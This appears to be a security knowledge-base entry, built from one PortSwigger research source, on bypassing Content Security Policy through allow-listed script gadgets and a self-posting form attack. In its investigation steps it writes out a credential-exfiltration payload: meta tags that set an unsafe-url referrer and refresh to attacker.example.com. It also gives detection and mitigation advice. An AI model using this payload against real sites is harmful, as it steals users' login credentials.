---
agent: threat
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 36
single_source_claims: 24
uncited_claims: 12
confidence: low
from_proposal: 20261121-191517.json
---

# CSP bypass via allow-list gadget matching and form-action credential exfiltration

## When it applies
- Web application penetration testing or bug bounty hunting where Content Security Policy is present.
- Investigations of credential theft from sites with HTML injection vulnerabilities despite CSP protections.
- Security audits of CSP configurations, especially when script-src allow-lists or form-action directives are used.

## Triage signals
- CSP header with script-src allow-list containing third-party domains (CDNs, analytics, ads, hosted libraries). [6e666e39d0c2d4fc]
- CSP with `default-src 'none'` but missing `form-action` directive or `form-action 'self'`. [6e666e39d0c2d4fc]
- HTML injection points (reflected XSS, DOM-based injection) on pages protected by CSP. [6e666e39d0c2d4fc]
- Sites with login forms or credential input fields where CSP blocks traditional XSS but HTML injection exists. [6e666e39d0c2d4fc]

## Investigation path
1. **Extract CSP policy from HTTP response headers.** Check both `Content-Security-Policy` and `Content-Security-Policy-Report-Only` headers. When multiple enforced CSP headers are present, a gadget must be allowed by ALL policies (intersection); report-only policies should be analyzed but marked informational since they block nothing. [6e666e39d0c2d4fc]

2. **Follow the browser fallback chain for script-src directives:** `script-src-elem` → `script-src` → `default-src` (first present wins). If none are present, scripts are unrestricted. Extract the effective allow-list of permitted script domains. [6e666e39d0c2d4fc]

3. **Match allow-listed domains against known gadget database.** Use cspbypass.com dataset (350+ gadgets: JSONP endpoints, AngularJS copies, other framework vulnerabilities). Look for domains hosting controllable callbacks or framework vulnerabilities that allow arbitrary JavaScript execution from allowed origins. Check for wildcards in allow-lists (*.example.com covers all subdomains). [6e666e39d0c2d4fc]

4. **Check for `strict-dynamic` in the CSP.** If present along with nonces, hashes, or unsafe-inline, the policy ignores host allow-lists, so JSONP/AngularJS gadgets won't work. Flag this caveat in your assessment. [6e666e39d0c2d4fc]

5. **For policies with `default-src 'none'` that block all scripts, check the `form-action` directive separately.** `form-action` does **NOT** inherit from `default-src`. If `form-action` is missing or set to `'self'`, forms can submit to the same page, enabling credential exfiltration without JavaScript. [6e666e39d0c2d4fc]

6. **When `form-action 'self'` or missing form-action is present with HTML injection, build a two-stage form attack:**
   - **Stage 1:** Inject a form with no action attribute (submits to self) containing a `<textarea name="<vulnerable_parameter>">` with the Stage 2 payload inside.
   - **Stage 2 payload (inside textarea):** Include `<meta name="referrer" content="unsafe-url"><meta http-equiv="refresh" content="5;url=https://attacker.example.com/">`.
   - **Execution:** First submission sends credentials and Stage 2 payload to the vulnerable parameter via GET query string. When the page reflects the textarea content, it renders the meta tags. The `referrer` meta forces the browser to send the full URL (including query string with credentials) in the Referer header. The `refresh` meta navigates to the attacker-controlled server after 5 seconds, leaking credentials via the Referer header. [6e666e39d0c2d4fc]

7. **Test the PoC.** Submit test credentials through the injected form and monitor Burp Collaborator (or private Collaborator instance) DNS/HTTP logs to catch Referer headers containing credentials. Credentials should appear in the Referer header after the meta-refresh delay. [6e666e39d0c2d4fc]

## Detection ideas
- **CSP with form-action misconfiguration + HTML injection:** Alert on HTTP responses where CSP is present AND (`form-action` is missing OR `form-action 'self'`) AND response body contains reflected user input AND response contains `<form>` tags. [6e666e39d0c2d4fc]
- **Credential exfiltration via Referer header:** Monitor for HTTP requests where the Referer header contains credential patterns (username=, password=, pass=, pwd=) and the navigation target is a different domain than the origin. Correlate with prior form submissions to the same page. [6e666e39d0c2d4fc]
- **Meta refresh to external domain with unsafe-url referrer policy:** Flag pages that render `<meta name="referrer" content="unsafe-url">` combined with `<meta http-equiv="refresh">` pointing to an external domain, especially when query string contains credential patterns. [6e666e39d0c2d4fc]

## Response checks
- Set explicit `form-action` directive in CSP; do not rely on `default-src` inheritance. If forms should only submit to the same origin, use `form-action 'self'` **and** ensure HTML injection is not possible.
- Sanitize or escape all reflected user input to prevent HTML injection, even when CSP is present.
- Use `Referrer-Policy: no-referrer` or `same-origin` headers to prevent full URL leakage in Referer headers.
- Avoid wildcards in script-src allow-lists (*.example.com); enumerate specific trusted subdomains.
- Audit third-party domains in CSP allow-lists against cspbypass.com and similar gadget databases.
- Consider migrating from allow-list-based CSP to nonce or hash-based CSP with `strict-dynamic` to eliminate gadget risk.

## Pitfalls
- **`form-action` does NOT inherit from `default-src`.** A tight `default-src 'none'` policy means nothing if `form-action` is missing or set to `'self'` and HTML injection exists. Always check `form-action` separately. [6e666e39d0c2d4fc]
- **CSP with `strict-dynamic` ignores host allow-lists.** JSONP/AngularJS gadgets won't work when nonces, hashes, or unsafe-inline are combined with `strict-dynamic`. Flag this caveat when present. [6e666e39d0c2d4fc]
- **Multiple enforced CSP headers require gadget intersection.** A gadget must be allowed by ALL policies, not just one. When hunting gadgets, check all CSP headers. [6e666e39d0c2d4fc]
- **Report-only CSP policies block nothing.** They generate reports but do not enforce restrictions. Treat them as informational when assessing exploitability. [6e666e39d0c2d4fc]
- **The self-posting form technique requires reflection.** If the vulnerable parameter is not reflected in the HTML response, the meta tags won't render and the attack fails. Confirm reflection before testing. [6e666e39d0c2d4fc]
- **The Referer header may be stripped by intermediate proxies or privacy extensions.** Test in a clean browser environment to confirm leakage. [6e666e39d0c2d4fc]

## Open questions
- What is the full list of 350+ gadgets from cspbypass.com and how frequently is it updated to catch new JSONP endpoints? [6e666e39d0c2d4fc]
- How common is the form-action misconfiguration in production CSP policies compared to allow-list gadgets? [6e666e39d0c2d4fc]
- Can the self-posting form technique be detected at the browser or WAF level before credentials are submitted? [6e666e39d0c2d4fc]
- What other CSP directives fail to inherit from default-src besides form-action, and do they enable similar attacks? [6e666e39d0c2d4fc]

## Sources
- 6e666e39d0c2d4fc-threat: https://portswigger.net/research/blind-trust-stealing-credentials-through-csp
